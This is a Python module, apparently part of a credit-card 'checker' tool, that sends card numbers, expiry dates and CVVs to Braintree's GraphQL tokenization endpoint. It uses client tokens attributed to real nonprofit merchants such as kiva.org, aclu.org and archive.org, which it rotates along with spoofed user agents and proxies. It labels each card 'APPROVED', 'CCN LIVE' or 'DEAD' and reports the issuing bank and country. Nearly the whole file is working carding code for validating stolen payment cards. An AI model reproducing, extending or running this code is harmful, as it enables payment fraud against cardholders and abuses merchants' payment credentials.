"""
Braintree API Gate - Real Braintree GraphQL API calls
Uses client tokens to tokenize cards and validate with the bank
"""

import requests
import time
import json
import base64
import random
from typing import Tuple, Dict, Optional
from user_agent import generate_user_agent
import warnings
warnings.filterwarnings('ignore')

# Braintree GraphQL endpoint
BRAINTREE_GRAPHQL_URL = "https://payments.braintree-api.com/graphql"

# Real Braintree client tokens from merchants
# Format: production_{merchant_id}_{public_key}
BRAINTREE_TOKENS = [
    {
        "merchant": "kiva.org",
        "token": "production_x6dwd3k4_f5swrg87wym8bx37",
    },
    {
        "merchant": "aclu.org",
        "token": "production_5vk7wvxb_y4td3k9mvg99sh6z",
    },
    {
        "merchant": "archive.org",
        "token": "production_x6ffdgk2_pqd7hz44swp6zvvw",
    },
]

_token_index = 0


def _get_rotated_token() -> Dict:
    """Get next token in rotation"""
    global _token_index
    token = BRAINTREE_TOKENS[_token_index % len(BRAINTREE_TOKENS)]
    _token_index += 1
    return token


def _parse_braintree_token(token: str) -> Dict:
    """
    Parse Braintree client token to extract merchant ID and public key
    """
    # Format: production_merchantId_publicKey or sandbox_merchantId_publicKey
    parts = token.split('_')
    if len(parts) >= 3:
        return {
            'environment': parts[0],
            'merchant_id': parts[1],
            'public_key': parts[2],
        }
    return {}


def _tokenize_card_braintree(session: requests.Session, client_token: str,
                              cc: str, mm: str, yy: str, cvv: str) -> Dict:
    """
    Tokenize card via Braintree GraphQL API
    This creates a payment method nonce that can be used for transactions
    """
    year = yy if len(yy) == 4 else f'20{yy}'
    
    # Parse token to get auth components
    token_parts = _parse_braintree_token(client_token)
    
    headers = {
        'Content-Type': 'application/json',
        'User-Agent': generate_user_agent(),
        'Accept': 'application/json',
        'Authorization': f'Basic {base64.b64encode(client_token.encode()).decode()}',
        'Braintree-Version': '2023-01-01',
    }
    
    # GraphQL mutation for card tokenization
    graphql_query = {
        "query": """
            mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
                tokenizeCreditCard(input: $input) {
                    paymentMethod {
                        id
                        usage
                        details {
                            ... on CreditCardDetails {
                                brandCode
                                last4
                                expirationMonth
                                expirationYear
                                bin
                                binData {
                                    issuingBank
                                    countryOfIssuance
                                    prepaid
                                    commercial
                                }
                            }
                        }
                    }
                }
            }
        """,
        "variables": {
            "input": {
                "creditCard": {
                    "number": cc,
                    "expirationMonth": mm,
                    "expirationYear": year,
                    "cvv": cvv
                }
            }
        }
    }
    
    start = time.time()
    
    try:
        r = session.post(BRAINTREE_GRAPHQL_URL, headers=headers, 
                        json=graphql_query, timeout=30)
        elapsed = time.time() - start
        
        result = {
            'status_code': r.status_code,
            'elapsed': elapsed,
            'response': None,
            'error': None,
            'raw': r.text[:1000],
        }
        
        try:
            result['response'] = r.json()
        except:
            result['error'] = 'Invalid JSON response'
        
        return result
        
    except requests.exceptions.Timeout:
        return {'error': 'Request timeout', 'elapsed': time.time() - start}
    except requests.exceptions.ConnectionError:
        return {'error': 'Connection error', 'elapsed': time.time() - start}
    except Exception as e:
        return {'error': str(e)[:50], 'elapsed': time.time() - start}


def _braintree_client_token_request(session: requests.Session, merchant: str) -> Dict:
    """
    Get a fresh client token from Braintree (if merchant endpoint available)
    This is typically done server-side but some sites expose endpoints
    """
    # This would require knowing the merchant's client token endpoint
    # For now, we'll use the static tokens
    return {'error': 'Static token mode'}


def _interpret_braintree_response(result: Dict, merchant: str) -> Tuple[str, bool]:
    """
    Interpret Braintree API response
    Returns (message, is_live)
    """
    elapsed = result.get('elapsed', 0)
    elapsed_str = f"[{elapsed:.2f}s]"
    
    if result.get('error'):
        # Check raw for clues
        raw = result.get('raw', '').lower()
        
        if 'cvv' in raw and ('invalid' in raw or 'fail' in raw):
            return (f"CCN LIVE ✅ CVV Mismatch | {merchant} {elapsed_str}", True)
        if 'expired' in raw:
            return (f"DECLINED ❌ Expired Card {elapsed_str}", True)
        if 'invalid' in raw and 'number' in raw:
            return (f"DEAD ❌ Invalid Card Number {elapsed_str}", False)
        
        return (f"ERROR ⚠️ {result['error']} {elapsed_str}", False)
    
    resp = result.get('response', {})
    if not resp:
        return (f"ERROR ⚠️ Empty response {elapsed_str}", False)
    
    # Check for GraphQL data
    if 'data' in resp:
        data = resp.get('data')
        
        if data and data.get('tokenizeCreditCard'):
            payment_method = data['tokenizeCreditCard'].get('paymentMethod', {})
            
            if payment_method:
                nonce = payment_method.get('id', '')
                details = payment_method.get('details', {})
                brand = details.get('brandCode', 'Unknown')
                last4 = details.get('last4', '****')
                bin_data = details.get('binData', {}) or {}
                bank = bin_data.get('issuingBank', 'Unknown Bank')
                country = bin_data.get('countryOfIssuance', 'XX')
                
                return (f"APPROVED ✅ {brand} ****{last4} | {bank} | {country} {elapsed_str}", True)
    
    # Check for GraphQL errors
    if 'errors' in resp:
        errors = resp['errors']
        if errors:
            error = errors[0]
            message = error.get('message', 'Unknown error')
            extensions = error.get('extensions', {})
            error_type = extensions.get('errorType', '')
            input_path = extensions.get('inputPath', [])
            
            message_upper = message.upper()
            
            # CVV errors indicate live card
            if 'CVV' in message_upper or 'CVC' in message_upper:
                return (f"CCN LIVE ✅ CVV Verification Failed | {merchant} {elapsed_str}", True)
            
            # Expiration errors
            if 'EXPIR' in message_upper:
                return (f"DECLINED ❌ Expired Card {elapsed_str}", True)
            
            # Invalid card number
            if 'INVALID' in message_upper and ('NUMBER' in message_upper or 'CREDIT CARD' in message_upper):
                return (f"DEAD ❌ Invalid Card Number {elapsed_str}", False)
            
            # Luhn check failure
            if 'LUHN' in message_upper:
                return (f"DEAD ❌ Failed Luhn Check {elapsed_str}", False)
            
            # Declined
            if 'DECLINE' in message_upper:
                return (f"DECLINED ❌ {message[:40]} {elapsed_str}", True)
            
            # Fraud
            if 'FRAUD' in message_upper:
                return (f"DECLINED ❌ Fraud Detected {elapsed_str}", True)
            
            # Processor declined
            if 'PROCESSOR' in message_upper:
                return (f"DECLINED ❌ Processor Declined {elapsed_str}", True)
            
            return (f"DECLINED ❌ {message[:40]} {elapsed_str}", True)
    
    # Check for 4xx/5xx errors
    status = result.get('status_code', 0)
    if status >= 400:
        raw = result.get('raw', '')
        if 'cvv' in raw.lower():
            return (f"CCN LIVE ✅ CVV Issue | {merchant} {elapsed_str}", True)
        if 'unauthorized' in raw.lower():
            return (f"ERROR ⚠️ Token Invalid {elapsed_str}", False)
        return (f"ERROR ⚠️ HTTP {status} {elapsed_str}", False)
    
    return (f"ERROR ⚠️ Unknown response {elapsed_str}", False)


def braintree_api_check(cc: str, mm: str, yy: str, cvv: str, proxy=None) -> Tuple[str, bool]:
    """
    Check card via Braintree GraphQL API
    Makes REAL API calls to Braintree
    
    Returns: (status_message, success)
    """
    session = requests.Session()
    
    if proxy:
        try:
            from gates.utilities import parse_proxy
            proxies = parse_proxy(proxy)
            if proxies:
                session.proxies = proxies
        except:
            pass
    
    # Try multiple tokens
    for attempt in range(len(BRAINTREE_TOKENS)):
        token_info = _get_rotated_token()
        client_token = token_info['token']
        merchant = token_info['merchant']
        
        result = _tokenize_card_braintree(session, client_token, cc, mm, yy, cvv)
        message, is_live = _interpret_braintree_response(result, merchant)
        
        # If we got a definitive answer, return it
        if is_live or 'DEAD' in message or 'APPROVED' in message:
            session.close()
            return (message, is_live)
        
        # If token is invalid, try next one
        if 'Token Invalid' in message or 'Unauthorized' in message.lower():
            continue
    
    session.close()
    return (message, False)


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str, proxy=None) -> str:
    """
    Wrapper function for main.py compatibility
    Returns just the status message (not the tuple)
    """
    message, success = braintree_api_check(card_num, card_mon, card_yer, card_cvc, proxy)
    return message


def health_check() -> bool:
    """Check if Braintree API is reachable"""
    try:
        r = requests.get("https://payments.braintree-api.com/", timeout=10)
        return r.status_code < 500
    except:
        return False


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 5:
        cc, mm, yy, cvv = sys.argv[1:5]
    else:
        cc = "4111111111111111"
        mm = "12"
        yy = "28"
        cvv = "123"
    
    print(f"Testing: {cc[:6]}...{cc[-4:]}")
    result, success = braintree_api_check(cc, mm, yy, cvv)
    print(f"Result: {result}")
    print(f"Success: {success}")
